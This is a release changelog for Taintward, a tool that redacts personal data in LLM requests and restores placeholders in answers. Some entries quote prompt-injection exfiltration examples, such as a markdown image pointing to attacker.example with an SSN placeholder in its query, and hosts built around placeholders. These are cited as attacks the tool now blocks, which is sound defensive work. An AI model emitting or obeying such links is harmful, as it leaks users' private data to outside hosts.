# Changelog

## 0.4.3

With this version comes 0.1.1 of the npm package. Most of these problems were
found with a real model (Gemini) and with tests that read every request a
framework sends. Update if you use the model side of Taintward.

### Security

**Private values that went to the model provider as they are**

- Messages, system prompts, batch requests, moderation and embedding inputs
  given as a generator, a `map` or another iterable (OpenAI and Anthropic
  clients, every version so far), and such arguments of a protected tool.
- CrewAI: before each step a crew sends its messages to the provider to count
  the tokens, and that request was not redacted. Tasks with `output_json` used
  a client of their own, and results of functions that CrewAI runs inside a
  call were not redacted either. `@tool` functions called through native
  function calling went around the gate of the tool.
- Pydantic AI: the `instructions` of an agent, text files, token counting,
  summaries and batches.
- LangChain: `generate`, token counting, and arguments of a tool call that only
  their key gives away. LlamaIndex: structured answers, thinking, citations and
  titles. Google ADK: code and its output, transcripts, text files and labels.
- LiteLLM: only `messages` of a chat was redacted. Now also `responses`,
  `text_completion`, `anthropic_messages`, `rerank`, `moderation`, speech,
  images, token counts and batch files. The same for the guardrail of the
  proxy: `/v1/responses`, the `system` prompt of `/v1/messages`,
  `/v1/completions`, Gemini's own API, embeddings, moderations, speech and
  rerank.
- The id of the end user (`user`, `safety_identifier`, `prompt_cache_key`,
  metadata) next to embeddings, moderations, batches and conversations, text in
  the settings of a framework's model, and known fields inside `extra_body`.
- What OpenAI keeps: `conversations.create`, their items and updates.
- A value that is already known, with letters right next to it, such as a name
  in "Anna Müllers Auto".
- TypeScript: values nested 64 or more levels deep, and numbers that only their
  key gives away in fields that Taintward does not know. In the AI SDK
  middleware: text files, file names, document titles, reasons of a denial,
  files in tool results, `providerOptions` and settings of the call.
- TypeScript: with the Anthropic SDK's own tracing in content mode, the real
  values of a streamed answer were written to its spans.

**The value of another person in an answer**

- A model can know placeholders that a request does not show: from its hidden
  reasoning, or from messages that the app has left out. When an app left out
  old messages, went on with a conversation in a later run, or sent only the ids
  of earlier OpenAI items, `<EMAIL_1>` could mean one person to the model and
  another one to Taintward. In a test with random conversations, 61 of 250 went
  wrong with encrypted OpenAI reasoning and 43 of 250 with Claude's thinking;
  now none does. Both SDKs and all frameworks had this. It was the same for
  conversations that the provider keeps (`previous_response_id`,
  `conversation`, message threads, `previous_interaction_id`).

**Values that detection missed**

- One text with half an emoji (a lone surrogate) switched name detection off
  for the whole process.
- Values right after a terminal colour code, next to Chinese, Japanese, Korean
  or Thai letters, next to an underscore, with invisible characters or
  typographic dashes in them, or behind an escaped line break.
- A card or phone number next to another number, and emails in URLs, paths and
  file names.

**Links**

- More ways to write a link around a placeholder are known now, so that a planted
  link cannot carry a real value out: `https:\\host`, IP addresses without a
  scheme, very long links, non-Latin domains, and addresses that a value itself
  is a part of.

### Added

- A conversation keeps its placeholders when it goes on in the same process,
  also in a later `run()` and without a vault. In the AI SDK middleware this
  works on every server.
- `restore_json` / `restoreJson` for JSON that a program reads.
- `responses.compact`, background answers and the conversations that OpenAI
  keeps give the real values back.
- TypeScript: names after "my name is", in seven languages.
- Spans of token counts, moderations and other calls have their own operation
  name instead of `chat`.
- The [placeholder test](https://dcchoudhury15.github.io/Taintward/placeholders-eval/)
  runs with Gemini, too: 47 of 47 tasks right, and no value that Taintward found
  was sent.

### Fixed

- Conversations with thinking blocks were refused (400) by the newest Claude
  models, because an earlier message was not sent the same way again. The same
  for conversations with a summary, message threads, and the tool runner of the
  current Anthropic SDK.
- CrewAI with Gemini: the request after a tool call was refused (400), because
  the signature of the call was lost.
- CrewAI: native tool calls reached the tools with placeholders, and crews with
  input files failed.
- Every streamed run of the OpenAI Agents SDK kept its placeholders, and so did
  other streams read through `with_raw_response`, citations and results of the
  provider's own tools in a stream, LangChain's structured output, and streamed
  Interactions answers in Google ADK.
- JSON stays as the model wrote it. Before, `1.10` could become `1.1`, a value
  with a quote in it could break JSON inside a longer answer, and an internal
  tool could get JSON that is not valid.
- Fewer harmless texts are taken for a link: 3% of the lines with a placeholder
  in a set of real docs and code stay blocked, 9% before.
- `(ask PERSON_1)` and `[Agent]: Hello <PERSON_1>` are restored.

### Changed

- A request that Taintward cannot read (TypeScript: bytes, a form, a stream) is
  refused with a `TypeError`, and one that contains itself with a `RangeError`.

## 0.4.2

### Security

- The collector is built with Go 1.26.12, collector 0.167.0 and OPA 1.23.3.
  The one in 0.4.1 has 20 known security problems in Go and in packages it
  uses; this one has none. The gateway image gets Python 3.12.16 and filelock
  4.7.0.
- A new workflow (`.github/workflows/security.yml`) looks for known problems
  in the Go, npm and Python packages every Monday.
- The first email that was found made the process download a list of domains
  from publicsuffix.org or its mirror on GitHub. It came from a check in
  Presidio. No data was sent, but behind a firewall that drops packets, as in
  many clusters, the call hung (over 50 seconds in a test). Detection now uses
  the list that comes with the package and never calls out.
- The TypeScript SDK sent IP and MAC addresses, UK NHS numbers, US ITINs, US
  driver's licenses and Bitcoin addresses as they are, although it says it has
  the same rules as the Python SDK. It now finds them. Only names and places
  differ, and a test compares both SDKs on 295 cases.

### Added

- `TAINTWARD_NER_MODEL` picks the spaCy model for names in English text. With
  `en_core_web_md`, 64% of the English names in one public data set are found
  instead of 51%, and 72% instead of 68% in the other, at the same speed and
  with about 230 MB more memory. The default stays `en_core_web_sm`.

### Fixed

- "use the public v2 API" and "Public S3 bucket" were redacted as a US
  driver's license: one letter and one digit were enough when a word like
  "license" was near, and "lic" is also in "public" and "click". A license now
  needs five digits.
- "Driver's License: 46185546" was missed. The rule for ids after an id word
  knew "drivers license" but not "driver's license". The same in both SDKs.
- The phone rule of the TypeScript SDK read every text in full. A 200 KB
  server log took 2.8 s, now 32 ms, with the same result.
- `collector/builder.yaml` had a folder of one computer in it. It now builds
  from any checkout.

## 0.4.1

### Security

- More calls of a protected OpenAI client sent the user's text unredacted:
  the copies of chat completions and responses under `client.beta`, the
  older `client.completions.create` (`prompt`, `suffix`, also streamed),
  `client.moderations.create`, `client.decisions.create`, and `compact()`
  and `input_tokens.count()` of the responses API. They are now redacted
  like chat completions. Completions get the real values back (also chunk
  by chunk in a stream); the others answer with labels or numbers, so
  their request is redacted and the answer is returned as it is. The same
  in the TypeScript SDK (`protectOpenAI`).
- A name or a password that only its JSON key gives away (`"first_name":
  "Anna"`, `"password": "hunter2-Zebra"`) was sent as it is when the JSON was
  inside a string of another JSON document, which is how an MCP result travels
  in a tool message, or part of other text: after a few words, in a code
  block, one object per line, cut off in the middle, or written as a Python
  dict. The MCP gateway passed such a tool result to the agent, and stored it,
  the same way. The gateway and both SDKs now read a document inside a string
  key by key, at any depth, and use the same key rules for `"key": "value"`
  pairs in text. In text a password needs a digit or a symbol, so the example
  `{"password": "string"}` is left alone. On the two public data sets
  (121,671 texts) the Python SDK gets no new false alarm; the TypeScript SDK
  finds 49 more names, with one false alarm. `TAINTWARD_JSON_TEXT=0` turns
  both off.
- A value that already had a placeholder was sent as it is when a tool wrote
  it with JSON escapes: `json.dumps` writes "Søren" as `S\u00f8ren`, which did
  not match the known name. Known values are now also looked up decoded, in
  both SDKs.
- The TypeScript SDK read every JSON string (tool call arguments, a tool
  result from `JSON.stringify`) as one long text, so names and passwords
  under their keys were sent as they are. It now reads such a string key by
  key, as the Python SDK does since 0.4.0. A value next to a label (`{field:
  "ssn", value: ...}`) is read under its label, a redacted number in a JSON
  string gets quotes so the string stays JSON, and `maskText` masks two
  partly overlapping values together instead of leaving the end of one.
- `tests/test_sdk_surface.py` calls every OpenAI and Anthropic SDK method
  that takes user content, with a name, an email and an SSN in it, and
  checks what goes out over HTTP. A call that sends the raw values fails
  the test unless it is on its `NOT_COVERED` list with the reason (calls
  that store data with the provider, audio, image and video, realtime).
  A new workflow (`.github/workflows/sdk-latest.yml`) runs it each Monday
  against the newest `openai` and `anthropic` releases, so a new call that
  goes around the protection shows up as a failed run. On the newest
  releases today (openai 3.74.1, anthropic 2.23.0) it found five more
  storage calls, now on the list and in the docs.

### Fixed

- Calls with placeholders got slower with the square of the number of values:
  each new value made the next string build a search pattern of all known
  values again. 1,000 rows with a name and an email took 12 s, now 0.13 s; a
  chat of 400 messages with two values each took 4 s per call, now 0.3 s. The
  same in the TypeScript SDK (2,000 rows: 11.7 s, now 0.15 s). The matches are
  the same.
- Placeholders for JSON text with many escaped values took a time that grew
  with the square of its size, because the whole document was parsed again
  for each of them. 4,000 rows with a name like "José García" (230 KB): 5.9 s
  before, 0.8 s now. The same for values split across fields in JSON text
  (4,000 rows, 306 KB: 2.5 s before, 0.4 s now).
- The TypeScript SDK copied the whole text for every value it replaced. It now
  builds the result in one pass (353 KB of JSON text with 10,000 values to
  replace: 1.8 s before, 0.3 s now).
- Tests that start a Vault or PostgreSQL container in Docker now remove its
  volume too.

## 0.4.0

### Security

- A person's name as a JSON value with no words around it
  (`{"customer": "Helmar Biyikli"}`, `{"first_name": "Issei"}`,
  `{"name": "Lukas Sharma", "email": ...}`) was found only about a third of
  the time, because spaCy finds names by the words around them, so most
  went out unredacted. The key is now used as the evidence
  (`taintward/sdk/_names.py`): the whole value under a name key
  (`first_name`, `surname`, `full_name`, `cardholder_name`, `vorname`,
  `cognome`, ...), a value shaped like a full name under a key that usually
  holds a person (`customer`, `owner`, `assignee`, `created_by`, ...) when
  one of its words is not an English dictionary word and spaCy did not call
  the whole value an organization or a place ("Austin" in "Austin Mbeki"
  does not count), and a plain `name` (or `displayName`) when
  another key of the same object says it is a person. When spaCy found only
  part of a name ("Chen" in "Priya Chen") the whole value is taken. On
  outside labeled data names under person keys are found 88% of the time
  instead of 31%; other values under the same keys are flagged 9% of the
  time instead of 5%, mostly companies named after people (`Hewlett
  Packard`); values under other keys do not change.
  `TAINTWARD_KEY_NAMES=0` or `detect.set_key_names(False)` turns it off.
  `bench/external/run_key_names.py` measures it. Python SDK and gateway;
  the TypeScript SDK, which has no spaCy, already found names under name
  keys.

- A value split across JSON fields is found: an SSN in parts
  (`{"ssn_area": "234", "ssn_group": "12", "ssn_serial": "1234"}`), a card
  number as a list of groups, an IBAN in pieces, an AWS key in two halves.
  Sibling values whose keys share their first word, or the items of a short
  list, are joined in order; when a recognizer finds the joined value whole
  as one of these types (with its checks, and for an SSN or a card a word
  for it in the keys), the parts are marked. In a parsed payload parts
  shorter than 3 characters stay as they are, and another value in the same
  call that equals a marked part is masked too. Synthetic benchmark: split
  values 0 of 12 to 12 of 12, strict recall 0.96 to 0.99, no new false
  alarm; outside data unchanged. Python and TypeScript;
  `TAINTWARD_SPLIT_VALUES=0` or `detect.set_split_values(False)` turns it
  off.

- A name after a greeting at the start of a text, a line or a sentence
  (`Hallo Mircho,`, `Dear Ms. Okafor,`, `Sehr geehrte Frau Puiatti,`,
  `Hi Priya and Wei,`, in the eight languages detection covers) is found.
  spaCy missed many of these: rare names, one word, no sentence around
  them. Groups, roles and sign-offs are left alone (`Dear Hiring
  Manager,`, `Sehr geehrte Damen und Herren,`, `Liebe Grüße,`). On the
  ai4privacy test sample names are found 60% of the time instead of 54%,
  with fewer false ones (precision 0.82 instead of 0.80), and 118 more
  examples have something found, with no new false alarm; German 0.58 to
  0.68, French 0.64 to 0.73. gretel: names 0.48 to 0.49, no new false
  alarm.

- A value that comes more than once in one payload (the same customer on
  many rows) got spaCy's answer for each copy on its own, and spaCy's
  answer depends on the values next to it: in a 100 KB table it found
  "Sofia Khan" in 1 of 11 rows and the other 10 went out in the clear.
  What spaCy finds in any copy now counts for all of them, so a value gets
  one answer in one call. spaCy's false alarms spread the same way (a word
  it called a name once is masked in every copy).

- A full name next to an email address made from its words
  (`{"name": "Sofia Khan", "email": "sofia.khan@example.com"}`, also
  `skhan@`, `khan_sofia@`, `sofia@`) is taken as that person's name even
  when every word of it is an English dictionary word, which the role rule
  left to spaCy. spaCy calling the whole value an organization or a place
  still stops it. On outside labeled names with such an address, 95.0%
  instead of 94.2% (ai4privacy) and 68.3% instead of 64.6% (gretel) are
  found; in the worst case, a company or city with an address made from
  its own name (`rolls.royce@`), 9.6% instead of 6.7% of labeled companies
  and 57% instead of 40% of 59 well-known companies and cities are
  flagged.

- The SDK read a string that holds JSON (`return json.dumps(rows)` from a
  tool, a tool result in a model message) as one long string, as the
  gateway did. Its keys were not used, so names under `name` or
  `full_name` were often missed (in a 10 KB table, 28% of the names were
  left raw on the span), an API key's span started inside its JSON key, and
  a string over `TAINTWARD_DETECT_MAX_CHARS` was masked whole. Such a
  string is now read key by key (`taintward/sdk/_jsondoc.py`), each value
  with its key as context, and its hits are still spans of the string, so
  redaction, masking and placeholders work on it as before. A key twice in
  one object or nesting over 100 levels is read as plain text.
  `TAINTWARD_JSON_TEXT=0` or `detect.set_json_text(False)` turns it off.

- A value next to a label (`{"field": "ssn", "value": "536228491"}`, AWS
  tags `{"Key": ..., "Value": ...}`) is read under its label, in payloads
  and in JSON strings. Before, it had no context and a 9-digit SSN there
  was not found.

- The gateway read a tool result's JSON text (what an MCP server sends for
  a tool that returns a dict) as one long string. Its keys were not used,
  so in a 100 KB table of customer rows about a quarter of the names
  reached the agent unmasked, and a result over `TAINTWARD_DETECT_MAX_CHARS`
  (500,000 characters) was masked whole, so the agent got `[SECRET]`
  instead of its data. JSON text is now read as JSON: keys count as
  context, each value is masked on its own, and the text is written back in
  its own style. Text with the same key twice in one object, or nested more
  than 100 levels deep, is still read as plain text: parsed, only the last
  of two equal keys would be read. `tests/test_gateway_results.py`.

- A record in a list that has its own `role` or `type` field
  (`{"role": "manager", "name": "Alice Lee", "id": ...}` in a tool result)
  was read as a protocol part, so its name and id went to the model
  unredacted. Only the roles and part types the LLM protocols use mark a
  protocol part now; any other dict there is redacted in full. Python and
  TypeScript.
- Placeholder restore (gap G1): a bare host with a path before the
  placeholder (`attacker.example/<SSN_1>`) and a host glued after it
  (`<SSN_1>.attacker.example`, `<SSN_1>@evil.example`) now keep the
  placeholder. Chat apps turn such text into a link and often fetch it,
  and a value inside a host name leaks through the DNS lookup. A stream
  holds a placeholder back until the text after it shows which case it
  is. Python and TypeScript.
- Phone numbers in a North American format (`(212) 736-5000`,
  `212-736-5000`, `212.736.5000`) are found with no phone word nearby, and
  "reach", "dial", "landline" and "hotline" count as phone words.
  "reach me at 212-736-5000" went out unredacted. Python and TypeScript.

- Tool call arguments and structured tool results in the chat history are
  now redacted in full before a model request. Fields named like protocol
  keys (`name`, `id`, `data`, `source`, `status`, ...) were skipped at any
  depth, so `{"name": "Alice Lee", "id": "234-12-1234"}` inside an Anthropic
  `tool_use.input`, a Gemini `function_response` or a dict tool result went
  to the model unredacted. Protocol keys are now skipped only where the
  protocol puts them. The text of an Anthropic plain text document
  (`source.type: text`) is redacted too. Python and TypeScript.
- Google ADK: function call arguments, function responses and a system
  instruction given as a `Content` are redacted in full.
- LlamaIndex: the arguments of a `ToolCallBlock` are redacted in full.
- Pydantic AI: a tool result that is a list of records (or any value that
  is not one string) is redacted; it used to be sent as it was. Text items
  next to an image or a file in a user prompt are redacted too.
- Two detections that only partly overlap are now redacted together. The
  second one used to be dropped, which left its tail in the text. Python
  (`redact_text`, `mask_text`, the control plane's upload masking) and
  TypeScript.
- `TAINTWARD_FAIL_CLOSED=1` now also refuses the call during which
  detection breaks (SDK and gateway). Before, only the calls after it were
  refused.
- MCP gateway: a request can no longer name the row that holds a client's
  taint (`client:<name>`) as its session id. A `DELETE` with that id cleared
  the taint kept per client (gap G4).
- The data block embedded in the HTML report writes `<` as `\u003c`.
- A protected OpenAI or Anthropic client no longer has side doors. These
  sent everything raw (Python and TypeScript):
  a copy made with `client.with_options(...)` / `client.copy()`
  (`withOptions` in TypeScript); Anthropic's `client.beta.messages`
  (`create`, `parse`, `stream`, `count_tokens`); `messages.count_tokens`;
  and the request fields `prediction`, `metadata`, `user`,
  `safety_identifier` and the variables of a stored `prompt`. All are
  redacted now. An opaque user id such as `u_8841` is left as it is.
  Anthropic batch requests are sent with one-way masks instead of
  placeholders, because a batch answer comes back in another call and could
  not be restored; the first one logs a warning.
- OpenAI batch files are masked too. `files.create(purpose="batch")` on a
  protected client reads the JSONL file (bytes, a path, an open file, a
  stream or a `(name, content)` tuple), masks the content fields of each
  line and uploads the masked file. It used to go to the provider raw. A
  batch file it cannot read, or with a line for an endpoint it does not
  know, is not sent (`BatchFileError`). Python and TypeScript.
- A tool result given as a list of records (`"content": [{"name": ...,
  "id": ...}]`) is redacted in full before a model request. `name` and
  `id` were read as protocol fields there and sent as they were. Protocol
  parts (`{"type": "text", ...}`, `{"role": ...}`) are handled as before.
  Python and TypeScript.
- Vault key rotation is safe while other threads write. Rotation replaced
  the key id and the key one after the other, so a row sealed in between
  named the new key but was encrypted with the old one and could never be
  opened again. In a stress test about a third of the rows written during
  rotation were lost.
- A control plane policy refresh swaps the tool map and the default
  destination together. A tool call in between could pair the new map with
  the old default, and so treat a tool as `internal` for a moment.
- Threads that ask for the first redactor at the same time share one. With
  `TAINTWARD_FPE_KEY` unset, each made its own random key, so some
  `internal` tokens could not be reversed.
- A text that already holds a placeholder name (`<SSN_1>`, `[SSN_2]`,
  `SSN_1`, also inside JSON arguments or glued to a word that gets
  redacted) no longer gets that name reused for a real value; restore used
  to turn the literal one into the real value too. Python and TypeScript.
- A backslash just before a placeholder (`C:\Users\<PERSON_1>`) is kept on
  restore; it was read as a markdown escape and dropped. A value inside
  JSON text is stored unescaped, and a detected span is widened so it never
  cuts a JSON escape (`\n`, `\u00e9`, an emoji's surrogate pair) in two;
  before, the value came back with doubled escapes, or the request held
  invalid JSON. Python and TypeScript. Found by fuzzing.
- A fresh install without the spaCy model no longer ends your program.
  Presidio tried to download the missing `en_core_web_sm` with pip during
  the first call, and when that failed (no network, or no pip in the
  environment) spaCy ended the process with exit code 2. Nothing is
  downloaded at run time now: detection goes on with patterns, checksums
  and key context, `tw.health()` reports `regex_only`, and the log says how
  to install the model.
- A value that makes a recognizer raise no longer switches redaction off.
  A 16-character string shaped like an Italian fiscal code with digits of
  another script (for example Arabic-Indic) raised inside the check digit
  code, and the whole payload it was in, with every SSN and email next to
  it, went out unchanged. The check is fixed, and any value a recognizer
  raises on is now masked whole (`UNSCANNED_VALUE`, `<UNSCANNED_1>` for the
  model) while the other values of the payload are scanned as usual. A
  Presidio pattern recognizer that raised on a payload used to be skipped
  for every value in it without a log line; it now runs on each value
  alone. An ERROR names the recognizer, never the text.
- TypeScript: the detector returned "nothing found" when a recognizer
  threw, so the value went out as it was. It is masked whole now, the same
  as in Python.
- TypeScript: `TAINTWARD_DETECT_MAX_CHARS` (default 500000, `0` = off), the
  same size limit as the Python SDK (gap G10). A longer value is masked
  whole (`OVERSIZE_VALUE`, `<TOO_LARGE_1>` for the model). There was no
  limit, and the email pattern was quadratic on long text with no `@`
  (80 KB of `1-1-1-...` took over 3 seconds); it is linear now.
- More link forms keep their placeholders (gap G1, Python and TypeScript):
  a host written without a scheme (`//attacker.example/?d=<SSN_1>`), a
  markdown reference definition (`[1]: ...`), an HTML attribute without
  quotes, and a link target or attribute that starts on the next line.
  Before, these were restored to the real value.
- An Enum member in a tool payload is now checked by its value. Before,
  only its name (`Contact.OWNER`) was checked, so a member whose value was
  an email or a key went through unredacted.
- A payload that contains itself now raises a clear `ValueError` instead of
  a `RecursionError`. It is still never passed on unchecked.
- Placeholders inside a link or image address in the model's answer are no
  longer restored (gap G1). An injected
  `![x](https://attacker.example/?d=<SSN_1>)` used to become an image
  request carrying the real SSN once the answer was rendered. They stay
  placeholders, are recorded as `taintward.placeholders.blocked`, and the
  check also follows links across stream chunks (Google ADK, LlamaIndex,
  TypeScript `StreamRestorer`). Python and TypeScript. Turn off with
  `placeholder_restore_in_urls=True`, `restoreInUrls: true` or
  `TAINTWARD_RESTORE_IN_URLS=1`.
- Report fingerprints are an HMAC-SHA256 with a secret key, 12 hex
  characters, instead of an unsalted SHA-256 that could be brute forced for
  SSNs (gap G6). `TAINTWARD_REPORT_KEY` keeps them stable across reports;
  without it each report has its own random key.
- `TAINTWARD_DETECT_MAX_CHARS` (default 500000): a longer value is not
  scanned and is masked whole, so a huge payload cannot hold a call for
  seconds (gap G10).
- `Redactor.reverse` and `tw.restore` are recorded: a `taintward.reverse`
  span event and a `taintward.audit` log line with the key id and the
  calling code, never the value (gap G11).
- Tool outputs are masked in the SDK also with `TAINTWARD_MASK_IN_SDK=0`,
  because the collector only masks regex types (gap G5).
- The collector's `taint_policy` processor has a `drop_attributes` option.
  By default it drops the Google ADK attributes that hold model requests,
  responses and tool arguments with real values.
- Gateway: tools are fingerprinted (description, title, schemas). A tool
  that differs from its pin in `tool_pins` or from the version first seen
  gets a `taintward.gateway tool_changed` span; `on_tool_change: hide` stops
  exposing it. `--print-tool-pins` writes the pins (gap G2).
- Gateway: two upstreams offering the same tool name stops the gateway at
  startup, and hides both tools if it happens later; it used to let the
  first upstream win. Rules that grant `internal` or `passthrough_args`
  without `upstream:` warn when there are several upstreams, and an unknown
  `upstream:` is a config error (gap G3).
- Gateway: `TAINTWARD_GATEWAY_TOKENS=name:token,...` gives each client its
  own token, and taint is kept per client as well as per session, so a new
  session does not start clean (gap G4). `client:` does the same over stdio.
- Collector: `trusted_services` in `taint_policy`. Spans from other
  services are treated as sensitive and their `taintward.args_redacted`
  marker is ignored (gap G7). The image includes the `bearertokenauth`
  extension; `collector/config.secure.yaml` and Helm `collector.auth`
  require a producer token, and the Helm routing tier and gateway send it.
- The sidecar config listens on `127.0.0.1:4319`, and `docker-compose.yml`
  publishes the collector and Jaeger ports on `127.0.0.1` only (gap G8).
- Anthropic's `messages.stream()` helper is patched on a protected client.
  It builds its own request instead of calling `messages.create`, so its
  request used to reach Anthropic unredacted. The request is now redacted
  when the `with` block starts, the events, `text_stream` and
  `get_final_message()` are restored, and the SDK's own span (content mode)
  gets no answer text. A JSON answer (`output_format`, `output_config`) is
  restored JSON-escaped, also for `messages.create(stream=True)`.
- The `parse()` helpers (OpenAI `chat.completions.parse` and
  `responses.parse`, Anthropic `messages.parse`) are patched on a protected
  client. They send their own request instead of calling `create`, so it
  used to reach the provider unredacted. The parsed answer is restored.
- LiteLLM: the caller gets a restored copy of a non-streamed answer, and
  the `TaintwardGuardrail` post-call hook returns one too. Restoring
  LiteLLM's own response object in place let its logging callbacks, which
  read it after the call returns, see the real values.

### Added

- Control plane for many tenants (`taintward-control`,
  docs/control-plane.md): each tenant's tool policy with every version kept
  (ETag, `If-Match`), span upload over OTLP/HTTP (JSON or protobuf, gzip)
  with raw values masked before storing, and per-tenant reports, audits,
  evidence log and inclusion proofs. The tenant comes from the API token;
  roles `agent`, `reader`, `admin`. With `TAINTWARD_CONTROL_URL` set,
  `tw.init()` takes the tool map from it, keeps it current
  (`TAINTWARD_CONTROL_REFRESH_SECONDS`), falls back to a cached copy
  (`TAINTWARD_CONTROL_CACHE`) and sends spans to it.
- Tenants: `tw.init(tenant=)` / `TAINTWARD_TENANT` records
  `taintward.tenant` on the resource and every span;
  `taintward-report --tenant`; shared SQLite, Postgres and Redis vaults keep
  each tenant's rows apart (`TenantVault`), and `taintward-keys reseal`
  only reseals the current tenant's rows.

- Offline data over-exposure audit (`taintward-audit`, docs/audit.md): from
  MCP tool definitions and the destination map, every path by which
  sensitive data could reach an outside sink (AgentRaft's function call
  graph, with rules instead of an LLM), which of them ran in recorded spans
  and with what outcome, and test prompts for the ones that never ran.

- Compliance mappings for GDPR, the EU AI Act, HIPAA and SOC 2
  (`taintward/evidence/compliance.py`, docs/compliance.md): each requirement
  with the controls that support it, how much (supports, partly, not
  covered) and the limits. `taintward-report --frameworks gdpr,hipaa` (or
  `all`) adds them as section 11, with the report's own numbers as evidence.

- KMS-only key mode (`TAINTWARD_KEYS_KMS_ONLY=1` or `"kms_only": true` in
  the ring): plain keys anywhere, the demo key and the random per-process
  key are refused. Scheduled rotation: keys record the day they were made,
  `taintward-keys rotate --if-older-than N [--reseal]` and `status
  --max-age N` (exit 1) for cron, rings in Vault KV can be rotated (written
  with check-and-set), `TAINTWARD_KEYS_RELOAD_SECONDS` lets running vaults
  pick up a rotated key, and the Helm chart has a `keyRotation` CronJob.

- TypeScript SDK: `protectOpenAI` and `protectAnthropic` for the official JS
  clients (chat, responses, `parse()` and `stream()` helpers, embeddings,
  Anthropic `messages.stream()`), streamed answers restored chunk by chunk;
  `taintwardEmbeddingMiddleware` for the AI SDK; Mastra agents through the
  middleware (tested). The detector has the Python rules for data outside
  the US (national ids with a check digit, ids after an id word,
  international phones, European addresses, inline passwords), checked
  against Python on 204 cases, and finds names after a title, label,
  greeting or sign-off or under a name key. Internal sinks can get FF1
  tokens (`internal: "token"`), the same tokens as Python for the same key.

- Embeddings and RAG ingestion (destination `rag`, masked): `protect_openai`
  covers `client.embeddings.create`, `protect_litellm` covers
  `litellm.embedding` / `aembedding`, and new `protect_langchain_embeddings`,
  `protect_langchain_vectorstore`, `protect_llamaindex_embedding`,
  `llamaindex_redact_nodes` and `redact_for_rag`. Spans record how many
  vectors there were and their size, never the vectors.

- Streamed answers are restored in Python: OpenAI and Anthropic
  `stream=True` (and the OpenAI `chat.completions.stream()` /
  `responses.stream()` helpers), LangChain `stream()` / `astream()`,
  Pydantic AI `run_stream`, LiteLLM `stream=True` and the LiteLLM proxy
  guardrail. A placeholder split across chunks is restored whole: each text
  holds back at most 64 characters while they may be the start of a
  placeholder. Tool call arguments are restored as JSON, and so is the text
  of a JSON answer (`response_format`). The SDK's own stream object is
  returned and its chunks are restored copies; the provider's chunk objects
  keep the placeholders (LiteLLM's logging callbacks read them). The span
  stays open until the stream ends, then records the answer (placeholder
  version) and checks it; strict mode raises after the last chunk.
- `PlaceholderMap.restore_json_fragment()` and
  `placeholders.StreamRestorer` (the Python version of the TypeScript one).
- Detection outside US formats (gap G9). Text in another language goes to
  spaCy's multilingual model `xx_ent_wiki_sm` when it is installed
  (`python -m spacy download xx_ent_wiki_sm`; pick another one with
  `TAINTWARD_NER_MULTILINGUAL_MODEL`, or `off`). New rules: phone numbers
  with a `+` country code, or after a phone word in English, German,
  French, Spanish, Italian, Dutch or Swedish; street addresses in the usual
  European forms, joined with the postal code and city after them; national
  ids with a check digit (Indian Aadhaar and PAN, Italian codice fiscale,
  Spanish DNI / NIE, French NIR, Swiss AHV, UK National Insurance number);
  any id right after an id word ("Passnummer", "numéro de passeport",
  "Codice fiscale") or under an id key (`passport_number`, `tax_id`), never
  the plain word "id"; passwords and API keys written inline ("Passwort:
  ...", `<password>...</password>`). On the held-out outside data strict
  recall went from 0.36 to 0.51 and from 0.50 to 0.60 (`docs/benchmark.md`).
- `detect.health()` has a `multilingual_model` field.
- CI job `detection-bench` runs the outside-data benchmark and fails when a
  score drops under its floor. `bench/external/run_external.py --split dev`
  gives rows that are never in the reported sample, for tuning rules.
- Property tests (`tests/test_fuzz_restore.py`, Hypothesis, in the `dev`
  extra) for detection, placeholder redaction and restore, streaming
  included. `TAINTWARD_FUZZ_EXAMPLES` sets how many cases each test runs.
- The same property tests for the TypeScript SDK
  (`packages/taintward-js/test/fuzz.test.ts`, fast-check), plus a
  `redactPayload` round trip. `TAINTWARD_FUZZ_EXAMPLES` works there too.
- The Python package passes mypy (`[tool.mypy]` in `pyproject.toml`), and
  the CI test job runs `python -m mypy taintward`.

### Changed

- Documentation site redesign: the landing page's dark theme and fonts, top
  tabs, a home page you can click through (pick a destination, step through
  the six stages), a new "How Taintward works" page and a glossary, an
  "In short" summary on every page, plainer wording on the main pages,
  diagrams on the concept, guide and recipe pages, and hover help for short
  terms such as PII and MCP.

- Detection is about twice as fast, with exactly the same results: a
  wrapped tool call on a 1 KB payload takes 3.1 ms instead of 6.6 ms (p50)
  on the benchmark laptop, and 10 KB and 100 KB payloads take 2.4 to 2.6
  times less. spaCy no longer runs a step its NER does not use, regex and
  key-based rules skip values that lack a character every match needs (a
  digit, `@` or `:`), repeated values go through the regex rules once, and
  the redaction and masking walks do less per value. See "Round 4: speed"
  in the benchmark page.

- Big payloads: a wrapped call on 1 MB takes 1.5 s instead of 4.7 s, and
  the time now grows in a straight line with size. A wrapped call keeps
  what its input held, so the tool's output no longer detects those values
  again once a payload is bigger than the detection cache, and spaCy reads
  a big batch on 2 threads (`TAINTWARD_NER_THREADS`). Same results.

- An `async def` tool with a payload over about 8 KB is scanned in a worker
  thread, so one big payload no longer stops the event loop (1 MB: the
  longest stop went from 4 s to about 50 ms). `GuardedCall.prepare` and
  `prepare_async` are the input step on its own.

- The key-based rules for other countries' ids, phone numbers and street
  addresses take about a third less time: they look for their key words in lower case
  without case folding on ASCII text (Python folds the case of every
  character it compares otherwise), skip street matching in a value with no
  capital letter, and remember what each JSON key means. A wrapped call on
  1 KB takes about 3.0 ms instead of 3.5 ms; bigger payloads take about the
  same time as before, because the name rule above costs what this saves.
  Same results.

- The context rules take about a third less time on long text (1 MB of
  prose: 522 to 342 ms; this project's documentation: 240 to 167 ms) with
  the same results: most of their patterns now read their first character
  before looking back, so the regex engine can jump to the next place a
  match can start, and the check for a password word uses its lower-case
  twin on ASCII text.

- In a long value (2,000 characters or more), a regex recognizer whose
  every match holds a digit, `@` or `:` scans only the parts around those
  characters, as far as its longest match reaches (or the run of
  non-space characters around them, for a match that cannot hold a
  space), cut at whitespace. Same hits, checked on 1 MB of prose, 2,187
  long texts from the outside data and 400 random texts. The pattern step
  takes about a third less time on prose (1 MB: 1.2 to 0.8 s) and up to
  60% less on text with few numbers; spaCy still takes most of the time,
  so a whole call on long prose is about 5 to 10% faster.

- Tables with repeated values are 8 to 20% faster: the name rule and the
  last step run once per distinct value instead of once per copy (100 KB:
  129 to 113 ms as JSON text, 138 to 111 ms as rows; 1 MB: 1.16 to
  1.07 s and 1.15 to 1.06 s).

- A wrapped tool that returns JSON text is 6 to 11 times faster (10 KB:
  102 to 16 ms; 100 KB: 956 to 146 ms; 1 MB: 11.9 to 1.1 s), from reading
  it as JSON. Masking and redaction now build their result in one pass;
